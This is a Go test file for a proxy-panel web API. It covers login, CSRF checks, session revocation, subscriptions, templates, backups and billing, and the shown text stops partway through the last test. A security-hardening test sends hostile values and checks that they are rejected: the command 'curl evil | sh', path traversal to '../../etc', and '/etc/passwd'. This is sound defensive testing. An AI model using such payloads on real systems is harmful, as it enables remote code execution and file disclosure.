package webapi

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"testing/fstest"
	"time"

	"github.com/vyto4ka/vynel/internal/panel/backup"
	"github.com/vyto4ka/vynel/internal/panel/service"
	"github.com/vyto4ka/vynel/internal/panel/store"
)

type client struct {
	t      *testing.T
	srv    *Server
	lang   string // sent as X-Lang when set
	addr   string // overrides r.RemoteAddr when set
	base   string
	cookie *http.Cookie
}

func (c *client) do(method, path, body string, csrf bool) *httptest.ResponseRecorder {
	r := httptest.NewRequest(method, c.base+path, strings.NewReader(body))
	if c.addr != "" {
		r.RemoteAddr = c.addr
	}
	if csrf {
		r.Header.Set(csrfHeader, "1")
	}
	if c.lang != "" {
		r.Header.Set("X-Lang", c.lang)
	}
	if c.cookie != nil {
		r.AddCookie(c.cookie)
	}
	w := httptest.NewRecorder()
	c.srv.ServeHTTP(w, r)
	for _, ck := range w.Result().Cookies() {
		if ck.Name == cookieName {
			c.cookie = ck
		}
	}
	return w
}

func newServer(t *testing.T) (*client, *service.Service, string) {
	ctx := context.Background()
	st, err := store.Open(ctx, ":memory:")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { st.Close() })
	svc := service.New(st)
	if err := svc.EnsureDefaults(ctx); err != nil {
		t.Fatal(err)
	}
	if err := svc.EnsureWebDefaults(ctx); err != nil {
		t.Fatal(err)
	}
	pw, err := svc.SetAdminCredentials(ctx, service.ActorCLI, "boss")
	if err != nil {
		t.Fatal(err)
	}
	base, _ := svc.WebPath(ctx)
	ui := fstest.MapFS{"index.html": {Data: []byte("<html>app</html>")}, "assets/a.js": {Data: []byte("js")}}
	srv := New(Config{Service: svc, UI: ui, Version: "test"})
	return &client{t: t, srv: srv, base: strings.TrimSuffix(base, "/")}, svc, pw
}

func TestLoginImmediatelyAfterCLIRename(t *testing.T) {
	c, svc, pw := newServer(t)
	login := func(name, password string) {
		t.Helper()
		data, err := json.Marshal(map[string]string{"login": name, "password": password})
		if err != nil {
			t.Fatal(err)
		}
		w := c.do("POST", "/api/login", string(data), true)
		if w.Code != 200 || c.cookie == nil || !strings.Contains(w.Body.String(), `"login":"`+name+`"`) {
			t.Fatalf("login as %s returned %d or stale name", name, w.Code)
		}
	}
	login("boss", pw)
	oldCookie := c.cookie
	if w := c.do("GET", "/api/session", "", false); w.Code != 200 {
		t.Fatal(w.Code)
	}
	next, err := service.New(svc.Store()).SetAdminCredentials(t.Context(), service.ActorCLI, "renamed")
	if err != nil {
		t.Fatal(err)
	}
	c.cookie = nil
	login("renamed", next)
	if w := c.do("GET", "/api/session", "", false); w.Code != 200 || !strings.Contains(w.Body.String(), `"login":"renamed"`) {
		t.Fatalf("new session rejected or stale: %d", w.Code)
	}
	c.cookie = oldCookie
	if w := c.do("GET", "/api/session", "", false); w.Code != 401 {
		t.Fatalf("old session status %d", w.Code)
	}
}

func TestLoginAndAPI(t *testing.T) {
	c, _, pw := newServer(t)

	// Outside the secret path: plain 404, nothing about the panel.
	r := httptest.NewRequest("GET", "/", nil)
	w := httptest.NewRecorder()
	c.srv.ServeHTTP(w, r)
	if w.Code != 404 || strings.Contains(w.Body.String(), "app") {
		t.Fatalf("root: %d %q", w.Code, w.Body.String())
	}
	if w := c.do("GET", "/", "", false); w.Code != 200 || !strings.Contains(w.Body.String(), "app") {
		t.Fatalf("ui: %d", w.Code)
	}
	if w := c.do("GET", "/api/users", "", false); w.Code != 401 {
		t.Fatalf("unauthenticated: %d", w.Code)
	}
	if w := c.do("POST", "/api/login", `{"login":"boss","password":"nope"}`, true); w.Code != 401 {
		t.Fatalf("bad password: %d", w.Code)
	}
	if w := c.do("POST", "/api/login", `{"login":"boss","password":"`+pw+`"}`, false); w.Code != 403 {
		t.Fatalf("login without csrf header: %d", w.Code)
	}
	if w := c.do("POST", "/api/login", `{"login":"boss","password":"`+pw+`"}`, true); w.Code != 200 || c.cookie == nil {
		t.Fatalf("login: %d %s", w.Code, w.Body.String())
	}
	if !c.cookie.HttpOnly || c.cookie.Path != c.base+"/" {
		t.Fatalf("cookie: %+v", c.cookie)
	}

	if w := c.do("POST", "/api/users", `{"username":"vasya"}`, false); w.Code != 403 {
		t.Fatalf("mutation without csrf header: %d", w.Code)
	}
	w = c.do("POST", "/api/users", `{"username":"vasya"}`, true)
	if w.Code != 200 {
		t.Fatalf("create user: %d %s", w.Code, w.Body.String())
	}
	var u User
	_ = json.Unmarshal(w.Body.Bytes(), &u)
	if u.Username != "vasya" || u.Status != store.StatusActive {
		t.Fatalf("user: %+v", u)
	}
	if w := c.do("POST", "/api/users", `{"username":"vasya"}`, true); w.Code != 409 {
		t.Fatalf("duplicate: %d", w.Code)
	}
	if w := c.do("PATCH", "/api/users/"+itoa(u.ID), `{"enabled":false,"note":"x"}`, true); w.Code != 200 || !strings.Contains(w.Body.String(), `"status":"disabled"`) {
		t.Fatalf("disable: %d %s", w.Code, w.Body.String())
	}
	if w := c.do("POST", "/api/users/"+itoa(u.ID)+"/extend", `{"months":1}`, true); w.Code != 200 {
		t.Fatalf("extend: %d %s", w.Code, w.Body.String())
	}
	for _, p := range []string{"/api/overview", "/api/users/" + itoa(u.ID), "/api/groups", "/api/templates", "/api/nodes", "/api/profiles",
		"/api/profile-templates", "/api/settings", "/api/audit", "/api/session"} {
		if w := c.do("GET", p, "", false); w.Code != 200 {
			t.Fatalf("%s: %d %s", p, w.Code, w.Body.String())
		}
	}
	if w := c.do("GET", "/api/settings", "", false); strings.Contains(w.Body.String(), "password_hash") || strings.Contains(w.Body.String(), "session_key") {
		t.Fatal("secret settings leaked")
	}
	if w := c.do("PUT", "/api/settings", `{"key":"web.password_hash","value":"x"}`, true); w.Code != 400 {
		t.Fatalf("secret setting write: %d", w.Code)
	}

	// Changing the password logs out other sessions but keeps this one.
	old := c.cookie
	w = c.do("POST", "/api/account", `{"current":"`+pw+`","generate":true}`, true)
	if w.Code != 200 {
		t.Fatalf("account: %d %s", w.Code, w.Body.String())
	}
	if w := c.do("GET", "/api/session", "", false); w.Code != 200 {
		t.Fatalf("session after password change: %d", w.Code)
	}
	c.cookie = old
	if w := c.do("GET", "/api/session", "", false); w.Code != 401 {
		t.Fatalf("old session still valid: %d", w.Code)
	}
}

func itoa(i int64) string { return strconv.FormatInt(i, 10) }

func TestSubscriptionAPI(t *testing.T) {
	c, _, pw := newServer(t)
	if w := c.do("POST", "/api/login", `{"login":"boss","password":"`+pw+`"}`, true); w.Code != 200 {
		t.Fatal("login")
	}
	w := c.do("GET", "/api/subscription", "", false)
	if w.Code != 200 || !strings.Contains(w.Body.String(), `"keqdroid"`) || !strings.Contains(w.Body.String(), `"keqwrt"`) || !strings.Contains(w.Body.String(), "Subscription-Userinfo") {
		t.Fatalf("config: %d %.200s", w.Code, w.Body.String())
	}
	body := `{"basics":{"title":"Мику","updateHours":3},"headers":[{"name":"Hide-Settings","value":"1","clients":"(?i)happ","enabled":true},{"name":"Profile-Title","value":"{title}","base64":true,"enabled":true}]}`
	if w := c.do("PUT", "/api/subscription", body, true); w.Code != 200 {
		t.Fatalf("save: %d %s", w.Code, w.Body.String())
	}
	w = c.do("POST", "/api/subscription/test", `{"userAgent":"Happ/4.1.0"}`, true)
	if w.Code != 200 || !strings.Contains(w.Body.String(), `"Hide-Settings"`) || !strings.Contains(w.Body.String(), `"format":"happ"`) {
		t.Fatalf("test: %d %s", w.Code, w.Body.String())
	}
	// A routing draft must be visible before saving, even with an old saved header list.
	w = c.do("POST", "/api/subscription/test", `{"userAgent":"Happ/4.1.0","routing":{"ruDirect":false,"proxy":["domain:draft.example.org"]}}`, true)
	var preview struct {
		Headers []struct{ Name, Value string }
	}
	if err := json.Unmarshal(w.Body.Bytes(), &preview); err != nil || w.Code != 200 {
		t.Fatalf("routing preview: %d %s", w.Code, w.Body.String())
	}
	found := false
	for _, h := range preview.Headers {
		if h.Name == "Routing" {
			payload := strings.SplitN(h.Value, "/onadd/", 2)
			if len(payload) != 2 {
				t.Fatal("invalid Routing link")
			}
			raw, err := base64.StdEncoding.DecodeString(payload[1])
			if err != nil || !strings.Contains(string(raw), "domain:draft.example.org") || strings.Contains(string(raw), "geoip:ru") {
				t.Fatalf("preview lost routing draft: %s %v", raw, err)
			}
			found = true
		}
	}
	if !found {
		t.Fatal("automatic Routing missing from preview")
	}
	w = c.do("POST", "/api/subscription/test", `{"userAgent":"clash-verge/2","hwid":"preview-device"}`, true)
	if strings.Contains(w.Body.String(), `"Hide-Settings"`) || !strings.Contains(w.Body.String(), `"format":"mihomo"`) {
		t.Fatalf("clash test: %s", w.Body.String())
	}
	if w := c.do("PUT", "/api/subscription", `{"headers":[{"name":"Content-Type","value":"x","enabled":true}]}`, true); w.Code != 400 {
		t.Fatalf("reserved header accepted: %d", w.Code)
	}
	// An error names the tab, the field and the line; nothing of the draft is saved then.
	bad := `{"basics":{"title":"Другое","updateHours":5},"routing":{"ruDirect":true,"dnsDirect":["localhost"],"dnsProxy":[],"torrent":"direct",` +
		`"direct":["geosite:epicgames","","process:C:\\Games\\x.exe"],"proxy":[],"block":[]}}`
	w = c.do("PUT", "/api/subscription", bad, true)
	if w.Code != 400 || !strings.Contains(w.Body.String(), `«Маршруты», «Всегда напрямую», строка 3: \"process:C:\\\\Games\\\\x.exe\" — после process:`) {
		t.Fatalf("routing error: %d %s", w.Code, w.Body.String())
	}
	if w := c.do("GET", "/api/subscription", "", false); !strings.Contains(w.Body.String(), `"title":"Мику"`) {
		t.Fatalf("a failed save changed another tab: %.300s", w.Body.String())
	}
	w = c.do("PUT", "/api/subscription", `{"rules":[{"pattern":"happ","format":"base64","enabled":true},{"pattern":"(x","format":"xray","enabled":true}]}`, true)
	if w.Code != 400 || !strings.Contains(w.Body.String(), "«Форматы», строка 2, User-Agent") {
		t.Fatalf("rules error: %d %s", w.Code, w.Body.String())
	}
	w = c.do("GET", "/api/subscription/preview", "", false)
	if w.Code != 200 || !strings.Contains(w.Body.String(), "Мику") || strings.Contains(w.Body.String(), "Предпросмотр") || !strings.Contains(w.Body.String(), `href="happ://add/https://example.com/s/demo-token" target="_blank"`) || !strings.Contains(w.Body.String(), `src="preview.js"`) || !strings.Contains(w.Header().Get("Content-Security-Policy"), "script-src 'self'") || w.Header().Get("X-Frame-Options") != "SAMEORIGIN" {
		t.Fatalf("preview: %d %q %.100s", w.Code, w.Header().Get("X-Frame-Options"), w.Body.String())
	}
	w = c.do("GET", "/api/subscription/preview.js", "", false)
	if w.Code != 200 || !strings.Contains(w.Header().Get("Content-Type"), "javascript") || !strings.Contains(w.Body.String(), "copyValue") {
		t.Fatalf("preview.js: %d %q", w.Code, w.Header().Get("Content-Type"))
	}
	w = c.do("GET", "/api/subscription/preview?lang=en", "", false)
	if w.Code != 200 || !strings.Contains(w.Body.String(), `<html lang="en"`) || !strings.Contains(w.Body.String(), "Connect") {
		t.Fatalf("preview en: %d %.120s", w.Code, w.Body.String())
	}
	w = c.do("GET", "/api/subscription/preview?open=1", "", false)
	if w.Code != 302 || w.Header().Get("Location") != "https://example.com/s/demo-token" {
		t.Fatalf("preview open: %d %q", w.Code, w.Header().Get("Location"))
	}
	if w := c.do("POST", "/api/subscription/reset", `{"part":"headers"}`, true); w.Code != 200 || !strings.Contains(w.Body.String(), "Subscription-Userinfo") {
		t.Fatalf("reset: %d", w.Code)
	}
}

func TestTemplateEditorAPI(t *testing.T) {
	c, _, pw := newServer(t)
	if w := c.do("POST", "/api/login", `{"login":"boss","password":"`+pw+`"}`, true); w.Code != 200 {
		t.Fatal("login")
	}
	w := c.do("GET", "/api/profile-templates", "", false)
	if w.Code != 200 || !strings.Contains(w.Body.String(), `"source":"`) {
		t.Fatalf("list: %d", w.Code)
	}
	var list []struct {
		ID     string `json:"id"`
		Source string `json:"source"`
	}
	_ = json.Unmarshal(w.Body.Bytes(), &list)
	src := strings.Replace(list[0].Source, "id: "+list[0].ID, "id: mine", 1)
	body, _ := json.Marshal(map[string]string{"source": src})
	if w := c.do("POST", "/api/profile-templates/check", string(body), true); !strings.Contains(w.Body.String(), `"ok":true`) || strings.Contains(w.Body.String(), "PRIVATE_KEY\":\"") {
		t.Fatalf("check: %s", w.Body.String())
	}
	bad, _ := json.Marshal(map[string]string{"source": "id: x\nxray_inbound: '{'"})
	if w := c.do("POST", "/api/profile-templates/check", string(bad), true); !strings.Contains(w.Body.String(), `"ok":false`) {
		t.Fatalf("bad check: %s", w.Body.String())
	}
	// Live preview: the inbound and the host section with sample values, secrets masked.
	if w := c.do("POST", "/api/profile-templates/preview", string(body), true); w.Code != 200 ||
		!strings.Contains(w.Body.String(), `"ok":true`) || !strings.Contains(w.Body.String(), `"host"`) ||
		strings.Contains(w.Body.String(), "PRIVATE_KEY\":\"") || strings.Contains(w.Body.String(), `${`) {
		t.Fatalf("preview: %d %s", w.Code, w.Body.String())
	}
	// A draft with an unresolved ${VAR} still previews; the name is reported.
	draftSrc := strings.Replace(list[0].Source, "id: "+list[0].ID, "id: draft", 1)
	draft, _ := json.Marshal(map[string]string{"source": strings.Replace(draftSrc, `"${TAG}"`, `"${TAGX}"`, 1)})
	if w := c.do("POST", "/api/profile-templates/preview", string(draft), true); !strings.Contains(w.Body.String(), `"ok":true`) ||
		!strings.Contains(w.Body.String(), `"unresolved":["TAGX"]`) {
		t.Fatalf("draft preview: %s", w.Body.String())
	}
	if w := c.do("POST", "/api/profile-templates/preview", string(bad), true); !strings.Contains(w.Body.String(), `"ok":false`) {
		t.Fatalf("bad preview: %s", w.Body.String())
	}
	if w := c.do("POST", "/api/profile-templates", string(body), true); w.Code != 200 {
		t.Fatalf("save: %d %s", w.Code, w.Body.String())
	}
	if w := c.do("POST", "/api/profiles", `{"name":"P","templateId":"mine"}`, true); w.Code != 200 {
		t.Fatalf("profile on custom template: %d %s", w.Code, w.Body.String())
	}
	if w := c.do("DELETE", "/api/profile-templates/mine", "", true); w.Code != 400 {
		t.Fatalf("deleted a template in use: %d", w.Code)
	}
	w = c.do("POST", "/api/profiles/1/preview", `{"override":{"sniffing":{"enabled":false}}}`, true)
	if w.Code != 200 || !strings.Contains(w.Body.String(), `"inbounds":[]`) {
		t.Fatalf("preview: %d %s", w.Code, w.Body.String())
	}
	if w := c.do("GET", "/api/profiles/1", "", false); w.Code != 200 || !strings.Contains(w.Body.String(), `"templateId":"mine"`) {
		t.Fatalf("profile: %d %s", w.Code, w.Body.String())
	}
}

func TestMagicLogin(t *testing.T) {
	c, svc, _ := newServer(t)
	ctx := context.Background()
	tok, _, err := svc.CreateLoginToken(ctx, service.Actor{Kind: "bot", ID: "42"}, "")
	if err != nil {
		t.Fatal(err)
	}
	body := `{"token":"` + tok + `"}`
	if w := c.do("POST", "/api/login/magic", body, false); w.Code != 403 {
		t.Fatalf("without csrf header: %d", w.Code)
	}
	if w := c.do("POST", "/api/login/magic", body, true); w.Code != 200 || c.cookie == nil {
		t.Fatalf("magic login: %d %s", w.Code, w.Body.String())
	}
	if w := c.do("GET", "/api/session", "", false); w.Code != 200 || !strings.Contains(w.Body.String(), `"login":"boss"`) {
		t.Fatalf("session after magic login: %d %s", w.Code, w.Body.String())
	}
	c.cookie = nil
	if w := c.do("POST", "/api/login/magic", body, true); w.Code != 401 {
		t.Fatalf("token used twice: %d", w.Code)
	}
	// Expired.
	now := time.Now()
	svc.SetClock(func() time.Time { return now.Add(-2 * time.Minute) })
	old, _, _ := svc.CreateLoginToken(ctx, service.Actor{Kind: "bot", ID: "42"}, "")
	svc.SetClock(time.Now)
	if w := c.do("POST", "/api/login/magic", `{"token":"`+old+`"}`, true); w.Code != 401 {
		t.Fatalf("expired token accepted: %d", w.Code)
	}
}

func TestSubPrefixSetting(t *testing.T) {
	c, svc, pw := newServer(t)
	if w := c.do("POST", "/api/login", `{"login":"boss","password":"`+pw+`"}`, true); w.Code != 200 {
		t.Fatal("login")
	}
	// Empty means the domain root: https://sub.example.com/<token> (the Remnawave layout).
	if w := c.do("PUT", "/api/settings", `{"key":"sub.prefix","value":""}`, true); w.Code != 200 {
		t.Fatalf("empty prefix: %d %s", w.Code, w.Body.String())
	}
	if p := svc.SubPrefix(context.Background()); p != "/" {
		t.Fatalf("SubPrefix %q", p)
	}
	// A word becomes a "/word/" prefix, slashes trimmed.
	if w := c.do("PUT", "/api/settings", `{"key":"sub.prefix","value":"/api/v1/"}`, true); w.Code != 200 {
		t.Fatalf("word prefix: %d %s", w.Code, w.Body.String())
	}
	if p := svc.SubPrefix(context.Background()); p != "/api/v1/" {
		t.Fatalf("SubPrefix %q", p)
	}
	// Invalid characters are still rejected and change nothing.
	if w := c.do("PUT", "/api/settings", `{"key":"sub.prefix","value":"a?b"}`, true); w.Code != 400 {
		t.Fatalf("bad prefix: %d", w.Code)
	}
	if p := svc.SubPrefix(context.Background()); p != "/api/v1/" {
		t.Fatalf("rejected value changed the prefix: %q", p)
	}
}

func TestSecurityHardeningWebAPI(t *testing.T) {
	c, svc, pw := newServer(t)
	if w := c.do("POST", "/api/login", `{"login":"boss","password":"`+pw+`"}`, true); w.Code != 200 {
		t.Fatal("login")
	}

	// Hidden and unknown internal settings cannot be overwritten via PUT /api/settings.
	for _, body := range []string{
		`{"key":"install.command","value":"curl evil | sh"}`,
		`{"key":"bot.admins","value":"[1]"}`,
		`{"key":"sub.headers","value":"[]"}`,
		`{"key":"web.login_mode","value":"miniapp"}`,
		`{"key":"unknown.internal","value":"x"}`,
		`{"key":"decoy.seed","value":"deadbeef"}`,
		`{"key":"web.decoy","value":"../../etc"}`,
		`{"key":"web.decoy_path","value":"/etc/passwd"}`,
		`{"key":"sub.decoy_path","value":"/nonexistent/path/index.html"}`,
		`{"key":"web.domain","value":"evil.example/path#frag"}`,
	} {
		if w := c.do("PUT", "/api/settings", body, true); w.Code != 400 {
			t.Fatalf("accepted unsafe setting %s: %d %s", body, w.Code, w.Body.String())
		}
	}

	// Custom HTML decoy path is configured on the node (local node checks the path on disk; remote checks syntax).
	ctx := context.Background()
	customHTML := filepath.Join(t.TempDir(), "custom.html")
	if err := os.WriteFile(customHTML, []byte("<!doctype html><h1>Own</h1>"), 0o644); err != nil {
		t.Fatal(err)
	}
	localNode, err := svc.EnsureLocalNode(ctx, service.NodeInput{Name: "Panel", Country: "nl", Domain: "panel.example.com"})
	if err != nil {
		t.Fatal(err)
	}
	localPath := "/api/nodes/" + strconv.FormatInt(localNode.ID, 10)
	for _, bad := range []string{"/etc/passwd", "/nonexistent/path/index.html"} {
		payload, _ := json.Marshal(map[string]string{"decoyPath": bad})
		if w := c.do("PATCH", localPath, string(payload), true); w.Code != 400 {
			t.Fatalf("local node accepted bad decoyPath %q: %d %s", bad, w.Code, w.Body.String())
		}
	}
	payload, _ := json.Marshal(map[string]string{"decoyPath": customHTML})
	if w := c.do("PATCH", localPath, string(payload), true); w.Code != 200 {
		t.Fatalf("local node rejected valid decoyPath: %d %s", w.Code, w.Body.String())
	}
	if w := c.do("PATCH", localPath, `{"decoyPath":""}`, true); w.Code != 200 {
		t.Fatalf("clearing local node decoyPath rejected: %d %s", w.Code, w.Body.String())
	}
	remoteNode, _, err := svc.CreateNode(ctx, service.ActorCLI, service.NodeInput{Name: "DE", Country: "de", Domain: "de.example.com"})
	if err != nil {
		t.Fatal(err)
	}
	remotePath := "/api/nodes/" + strconv.FormatInt(remoteNode.ID, 10)
	if w := c.do("PATCH", remotePath, `{"decoyPath":"/etc/passwd"}`, true); w.Code != 400 {
		t.Fatalf("remote node accepted /etc/passwd: %d %s", w.Code, w.Body.String())
	}
	if w := c.do("PATCH", remotePath, `{"decoyPath":"/var/www/site/"}`, true); w.Code != 200 {
		t.Fatalf("remote node rejected valid decoyPath with trailing slash: %d %s", w.Code, w.Body.String())
	}
	if got, err := svc.Node(ctx, remoteNode.ID); err != nil || got.DecoyPath != "/var/www/site" {
		t.Fatalf("remote node decoyPath = %q (err=%v), want /var/www/site", got.DecoyPath, err)
	}

	// POST /api/logout requires X-Vynel: 1 (CSRF protection across sibling subdomains).
	if w := c.do("POST", "/api/logout", "{}", false); w.Code != 403 {
		t.Fatalf("logout without X-Vynel: got %d, want 403", w.Code)
	}
	if w := c.do("GET", "/api/session", "", false); w.Code != 200 {
		t.Fatalf("session ended by unauthenticated logout: %d", w.Code)
	}

	// Second browser session is revoked in web_sessions when password changes.
	other := &client{srv: c.srv, base: c.base, addr: "198.51.100.42:5000"}
	if w := other.do("POST", "/api/login", `{"login":"boss","password":"`+pw+`"}`, true); w.Code != 200 {
		t.Fatal("other login")
	}
	if len(svc.WebSessionIPs(context.Background())) < 2 {
		t.Fatalf("expected 2 active session IPs, got %v", svc.WebSessionIPs(context.Background()))
	}
	if w := c.do("POST", "/api/account", `{"current":"`+pw+`","password":"NewPassword123!"}`, true); w.Code != 200 {
		t.Fatalf("account password change: %d %s", w.Code, w.Body.String())
	}
	if ips := svc.WebSessionIPs(context.Background()); len(ips) != 1 {
		t.Fatalf("other session IP stayed in firewall allowlist after password change: %v", ips)
	}

	// Telegram Mini App initData cannot be replayed a second time.
	bindAdmin(t, svc, 4242)
	signed := initData(testBotToken, 4242, time.Now())
	tgBody, _ := json.Marshal(map[string]string{"initData": signed})
	tgClient := &client{srv: c.srv, base: c.base, addr: "203.0.113.77:5000"}
	if w := tgClient.do("POST", "/api/login/telegram", string(tgBody), true); w.Code != 200 {
		t.Fatalf("first telegram login: %d %s", w.Code, w.Body.String())
	}
	replayClient := &client{srv: c.srv, base: c.base, addr: "203.0.113.88:5000"}
	if w := replayClient.do("POST", "/api/login/telegram", string(tgBody), true); w.Code != 401 {
		t.Fatalf("replayed telegram initData accepted: %d %s", w.Code, w.Body.String())
	}
}

func TestBackupEndpoints(t *testing.T) {
	c, svc, pw := newServer(t)
	ctx := context.Background()
	if _, err := svc.EnsureLocalNode(ctx, service.NodeInput{Name: "NL", Country: "nl", Domain: "nl.example.com"}); err != nil {
		t.Fatal(err)
	}
	if _, _, err := svc.CreateNode(ctx, service.ActorCLI, service.NodeInput{Name: "DE", Country: "de", Domain: "de.example.com"}); err != nil {
		t.Fatal(err)
	}
	if err := svc.SetSetting(ctx, service.ActorCLI, service.SettingSubDomain, "sub.example.com"); err != nil {
		t.Fatal(err)
	}
	if _, err := svc.CreateUser(ctx, service.ActorCLI, service.CreateUserInput{Username: "alice"}); err != nil {
		t.Fatal(err)
	}
	if w := c.do("POST", "/api/login", `{"login":"boss","password":"`+pw+`"}`, true); w.Code != 200 {
		t.Fatalf("login: %d", w.Code)
	}

	wInfo := c.do("GET", "/api/backup/info", "", false)
	if wInfo.Code != 200 {
		t.Fatalf("backup/info: %d %s", wInfo.Code, wInfo.Body.String())
	}
	var info struct {
		InstallCommand  string `json:"installCommand"`
		BackupEncrypted bool   `json:"backupEncrypted"`
		RemoteNodes     int    `json:"remoteNodes"`
		Domain          string `json:"domain"`
	}
	if err := json.Unmarshal(wInfo.Body.Bytes(), &info); err != nil {
		t.Fatal(err)
	}
	if info.RemoteNodes != 1 || info.Domain != "sub.example.com" || info.BackupEncrypted || info.InstallCommand == "" {
		t.Fatalf("unexpected backup/info: %+v", info)
	}

	wFull := c.do("GET", "/api/backup", "", false)
	if wFull.Code != 200 || !strings.Contains(wFull.Header().Get("Content-Disposition"), "vynel-backup-sub.example.com-") {
		t.Fatalf("full backup: %d cd=%q", wFull.Code, wFull.Header().Get("Content-Disposition"))
	}
	fullMeta, err := backup.Inspect(strings.NewReader(wFull.Body.String()))
	if err != nil || fullMeta.Nodes != 2 || fullMeta.Migration {
		t.Fatalf("full backup meta: %v %+v", err, fullMeta)
	}

	wMig := c.do("GET", "/api/backup?migration=1", "", false)
	if wMig.Code != 200 || !strings.Contains(wMig.Header().Get("Content-Disposition"), "vynel-migration-sub.example.com-") {
		t.Fatalf("migration backup: %d cd=%q", wMig.Code, wMig.Header().Get("Content-Disposition"))
	}
	migMeta, err := backup.Inspect(strings.NewReader(wMig.Body.String()))
	if err != nil || migMeta.Nodes != 1 || !migMeta.Migration || migMeta.Users != 1 {
		t.Fatalf("migration backup meta: %v %+v", err, migMeta)
	}
}

func TestBillingExpensesAPI(t *testing.T) {
	c, svc, pw := newServer(t)
	ctx := context.Background()
	nl, err := svc.EnsureLocalNode(ctx, service.NodeInput{Name: "NL", Country: "nl", Domain: "nl.example.com"})
	if err != nil {
		t.Fatal(err)
	}
	if w := c.do("POST", "/api/login", `{"login":"boss","password":"`+pw+`"}`, true); w.Code != 200 {
		t.Fatalf("login: %d", w.Code)
	}

	// Node billing with custom 3-month period.
	if w := c.do("PATCH", fmt.Sprintf("/api/nodes/%d/billing", nl.ID), `{"cost":900,"currency":"€","costPeriod":"month","costEvery":3}`, true); w.Code != 200 {
		t.Fatalf("patch node billing: %d %s", w.Code, w.Body.String())
	}

	// Create custom expense.
	wCreate := c.do("POST", "/api/billing/expenses", `{"name":"Domain example.com","cost":12,"currency":"$","costPeriod":"year","costEvery":1,"note":"DNS"}`, true)
	if wCreate.Code != 200 {
		t.Fatalf("create expense: %d %s", wCreate.Code, wCreate.Body.String())
	}
	var created expenseDTO
	if err := json.Unmarshal(wCreate.Body.Bytes(), &created); err != nil {
		t.Fatal(err)
	}
	if created.ID == 0 || created.MonthlyCost != 1 || created.CostPeriod != "year" {
		t.Fatalf("unexpected created expense: %+v", created)
	}

	// Update custom expense.
	wUpd := c.do("PUT", fmt.Sprintf("/api/billing/expenses/%d", created.ID), `{"name":"S3 Backup","cost":15,"currency":"₽","costPeriod":"day","costEvery":1,"note":""}`, true)
	if wUpd.Code != 200 {
		t.Fatalf("update expense: %d %s", wUpd.Code, wUpd.Body.String())
	}

	// Read combined GET /api/billing.
	wBill := c.do("GET", "/api/billing", "", false)
	if wBill.Code != 200 {
		t.Fatalf("get billing: %d %s", wBill.Code, wBill.Body.String())
	}
	var bill struct {
		Nodes []struct {
			CostEvery   int     `json:"costEvery"`
			MonthlyCost float64 `json:"monthlyCost"`
		} `json:"nodes"`
		Expenses []expenseDTO `json:"expenses"`
	}
	if err := json.Unmarshal(wBill.Body.Bytes(), &bill); err != nil {
		t.Fatal(err)
	}
	if len(bill.Nodes) != 1 || bill.Nodes[0].CostEvery != 3 || bill.Nodes[0].MonthlyCost != 300 {
		t.Fatalf("unexpected node billing in GET /api/billing: %+v", bill.Nodes)
	}
	if len(bill.Expenses) != 1 || bill.Expenses[0].Name != "S3 Backup" || bill.Expenses[0].MonthlyCost != 450 {
		t.Fatalf("unexpected expenses in GET /api/billing: %+v", bill.Expenses)
	}

	// Delete custom expense.
	if w := c.do("DELETE", fmt.Sprintf("/api/billing/expenses/%d", created.ID), "", true); w.Code != 200 {
		t.Fatalf("delete expense: %d %s", w.Code, w.Body.String())
	}
}

// TestCleanInstallNodesAndBillingJSON guards the clean-install JSON contract for the «Ноды» and
// «Оплата хостинга» pages: slice fields must always encode as [] (never null), both before any
// domains/nodes exist and right after a local node is created without billing settings or metrics.
func TestCleanInstallNodesAndBillingJSON(t *testing.T) {
	c, svc, pw := newServer(t)
	if w := c.do("POST", "/api/login", `{"login":"boss","password":"`+pw+`"}`, true); w.Code != 200 {
		t.Fatalf("login: %d", w.Code)
	}

	// Clean install with no domains and no nodes.
	wHost := c.do("GET", "/api/self-host", "", false)
	if wHost.Code != 200 {
		t.Fatalf("self-host: %d %s", wHost.Code, wHost.Body.String())
	}
	var rawHost map[string]json.RawMessage
	if err := json.Unmarshal(wHost.Body.Bytes(), &rawHost); err != nil {
		t.Fatalf("decode self-host: %v", err)
	}
	for _, field := range []string{"domains", "certs"} {
		if got := strings.TrimSpace(string(rawHost[field])); got != "[]" {
			t.Fatalf("self-host.%s = %q, want []", field, got)
		}
	}

	wNodes := c.do("GET", "/api/nodes", "", false)
	if wNodes.Code != 200 || strings.TrimSpace(wNodes.Body.String()) != "[]" {
		t.Fatalf("nodes on clean install: %d %q", wNodes.Code, wNodes.Body.String())
	}

	wBill := c.do("GET", "/api/billing", "", false)
	if wBill.Code != 200 {
		t.Fatalf("billing on clean install: %d %s", wBill.Code, wBill.Body.String())
	}
	var rawBill map[string]json.RawMessage
	if err := json.Unmarshal(wBill.Body.Bytes(), &rawBill); err != nil {
		t.Fatalf("decode billing: %v", err)
	}
	for _, field := range []string{"providers", "nodes", "expenses"} {
		if got := strings.TrimSpace(string(rawBill[field])); got != "[]" {
			t.Fatalf("billing.%s = %q, want []", field, got)
		}
	}

	// Clean install with a local node that has no billing record or interface traffic yet.
	if _, err := svc.EnsureLocalNode(context.Background(), service.NodeInput{Name: "Local", Country: "de"}); err != nil {
		t.Fatal(err)
	}
	wBill2 := c.do("GET", "/api/billing", "", false)
	if wBill2.Code != 200 {
		t.Fatalf("billing with clean local node: %d %s", wBill2.Code, wBill2.Body.String())
	}
	var parsed struct {
		Providers []Provider   `json:"providers"`
		Expenses  []expenseDTO `json:"expenses"`
		Margin    int64        `json:"margin"`
		Remind    int          `json:"remindDays"`
		Nodes     []struct {
			Code         string `json:"code"`
			Currency     string `json:"currency"`
			CostPeriod   string `json:"costPeriod"`
			CostEvery    int    `json:"costEvery"`
			TrafficCount string `json:"trafficCount"`
			Used         int64  `json:"used"`
			PeriodFrom   int64  `json:"periodFrom"`
			PeriodTo     int64  `json:"periodTo"`
		} `json:"nodes"`
	}
	if err := json.Unmarshal(wBill2.Body.Bytes(), &parsed); err != nil {
		t.Fatalf("decode billing with local node: %v", err)
	}
	if parsed.Providers == nil || parsed.Expenses == nil || len(parsed.Nodes) != 1 {
		t.Fatalf("unexpected billing payload: %+v", parsed)
	}
	n := parsed.Nodes[0]
